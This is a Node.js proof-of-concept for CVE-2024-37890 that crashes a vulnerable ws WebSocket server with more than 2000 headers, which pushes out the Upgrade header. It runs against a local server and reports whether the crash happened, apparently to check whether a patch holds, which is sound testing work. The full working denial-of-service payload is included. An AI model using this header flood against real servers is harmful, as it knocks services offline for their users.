// PoC for CVE-2024-37890 (CWE-476): ws server crashes when a request carries
// more headers than server.maxHeadersCount (default 2000). Node drops the
// excess headers, so the Upgrade header is dropped and the base server does
// `req.headers.upgrade.toLowerCase()` on undefined -> TypeError thrown out of
// the 'upgrade' handler -> uncaught exception crashes the whole server/process.
// The fix guards `upgrade === undefined` and replies 400 instead.
// Advisory repro, adapted to detect the crash in-process.
const http = require('http');
const WebSocket = require('ws');

let decided = false;
function decide(marker, detail) {
  if (decided) return;
  decided = true;
  if (detail) console.log(detail);
  console.log(marker);
  // Give stdout a tick to flush, then exit cleanly.
  setTimeout(() => process.exit(0), 50);
}

// The crash surfaces as an uncaught TypeError from the server's upgrade handler.
process.on('uncaughtException', (err) => {
  const msg = String(err && err.message);
  if (err instanceof TypeError && /toLowerCase|Cannot read propert/i.test(msg)) {
    decide('POC_EXPLOIT_SUCCEEDED', 'server crashed: ' + err.name + ': ' + msg);
  } else {
    decide('POC_BLOCKED', 'unexpected error: ' + msg);
  }
});

const wss = new WebSocket.Server({ port: 0 }, function () {
  const chars = "!#$%&'*+-.0123456789abcdefghijklmnopqrstuvwxyz^_`|~".split('');
  const headers = {};
  let count = 0;
  for (let i = 0; i < chars.length; i++) {
    if (count === 2000) break;
    for (let j = 0; j < chars.length; j++) {
      headers[chars[i] + chars[j]] = 'x';
      if (++count === 2000) break;
    }
  }
  // These ws-handshake headers are added AFTER the 2000 junk headers, so the
  // receiving server drops them (maxHeadersCount) -> req.headers.upgrade is
  // undefined on the vulnerable path.
  headers.Connection = 'Upgrade';
  headers.Upgrade = 'websocket';
  headers['Sec-WebSocket-Key'] = 'dGhlIHNhbXBsZSBub25jZQ==';
  headers['Sec-WebSocket-Version'] = '13';

  const req = http.request({
    headers,
    host: '127.0.0.1',
    port: wss.address().port
  });
  // On the patched server we get a normal HTTP response (400) instead of a crash.
  req.on('response', (res) => {
    decide('POC_BLOCKED', 'server responded HTTP ' + res.statusCode + ' (no crash)');
  });
  req.on('upgrade', () => {
    decide('POC_BLOCKED', 'handshake completed (no crash)');
  });
  req.on('error', () => {}); // socket may reset on crash; handled via timeout/uncaught
  req.end();
});

wss.on('error', () => {});

// Safety net: if nothing decided, treat as blocked.
setTimeout(() => decide('POC_BLOCKED', 'timeout: no crash observed'), 8000);
